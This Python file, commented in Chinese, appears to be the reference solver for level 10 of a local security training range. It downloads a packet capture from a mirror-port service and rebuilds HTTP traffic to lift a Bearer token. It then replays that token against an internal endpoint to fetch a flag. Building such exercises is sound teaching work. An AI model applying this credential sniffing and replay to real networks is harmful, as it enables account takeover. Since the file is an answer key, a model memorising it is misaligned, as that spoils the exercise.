"""l10 预期解法：下载镜像口抓包 → 按 TCP 流还原 HTTP → 取请求头里的凭据 → 调业务面。

走的是真实链路：真的下载 pcap（二进制）、真的用 range_lib.pcap 解析、
真的把凭据带到业务端口上用一次。
"""
from __future__ import annotations

import json
import os
import re
import time
import urllib.error
import urllib.request

ENTRY = None          # 便于排除：不读 ctx.flag、不读 fixtures


def _port(svcs, name: str) -> int:
    return next(s["port"] for s in svcs if s["name"] == name)


def _open(url: str, headers: dict | None = None, timeout: float = 15.0):
    req = urllib.request.Request(url, headers={"User-Agent": "range-selftest/1.0",
                                               **(headers or {})})
    return urllib.request.build_opener(urllib.request.ProxyHandler({})).open(req, timeout=timeout)


def _get(url: str, headers: dict | None = None, timeout: float = 15.0):
    try:
        with _open(url, headers, timeout) as resp:
            return resp.status, dict(resp.headers), resp.read()
    except urllib.error.HTTPError as exc:
        return exc.code, dict(exc.headers or {}), exc.read()


def solve(level, ctx, svcs):
    cluster = _port(svcs, "cluster")
    tap = _port(svcs, "tap")

    # 1) 旁路口：先确认它在（首页），再下载原始抓包
    status, _h, _b = _get(f"http://127.0.0.1:{tap}/")
    for _ in range(20):
        if status == 200:
            break
        time.sleep(0.25)
        status, _h, _b = _get(f"http://127.0.0.1:{tap}/")
    if status != 200:
        raise RuntimeError(f"镜像口首页不可用 {status}")
    status, headers, data = _get(f"http://127.0.0.1:{tap}/capture.pcap")
    # 抓包缓冲区是环形的，启动瞬间可能还没填上；像真实工具那样重试几次再判失败。
    for _ in range(20):
        if status == 200 and data:
            break
        time.sleep(0.25)
        status, headers, data = _get(f"http://127.0.0.1:{tap}/capture.pcap")
    if status != 200 or not data:
        raise RuntimeError(f"抓包下载失败 {status}（len={len(data)}）")
    if not data.startswith(b"\xd4\xc3\xb2\xa1"):
        raise RuntimeError(f"下载到的不是经典 pcap：{data[:8]!r}")
    # 存一份到运行目录，方便教师用工具/分析器复看
    out = os.path.join(ctx.run_dir, "capture.pcap")
    with open(out, "wb") as fh:
        fh.write(data)

    # 2) 按 TCP 流还原 HTTP，找带凭据的请求
    from range_lib import pcap as PC
    packets = PC.read_pcap(data)
    msgs = PC.http_messages(packets)
    if not msgs:
        raise RuntimeError(f"抓包里有 {len(packets)} 个包，但没还原出 HTTP")
    token = ""
    for m in msgs:
        if m["kind"] != "request":
            continue
        auth = m["headers"].get("authorization", "")
        hit = re.search(r"Bearer\s+(\S+)", auth)
        if hit:
            token = hit.group(1)
            break
    if not token:
        raise RuntimeError(f"HTTP 请求里没有 Bearer 凭据（{len(msgs)} 条消息）")

    # 3) 凭证复用：把凭据带回业务面
    status, _h, body = _get(f"http://127.0.0.1:{cluster}/internal/whoami",
                            {"Authorization": f"Bearer {token}"})
    if status != 200:
        raise RuntimeError(f"业务面拒绝了该凭据：{status} {body[:160]!r}")
    try:
        payload = json.loads(body.decode("utf-8", "replace"))
    except Exception as exc:
        raise RuntimeError(f"业务面响应不是 JSON：{exc}") from exc
    blob = json.dumps(payload, ensure_ascii=False)
    m = re.search(r"DSEC\{l10-[0-9a-f]+\}", blob)
    if not m:
        raise RuntimeError(f"响应里没有要提交的值：{blob[:200]}")
    return m.group(0)
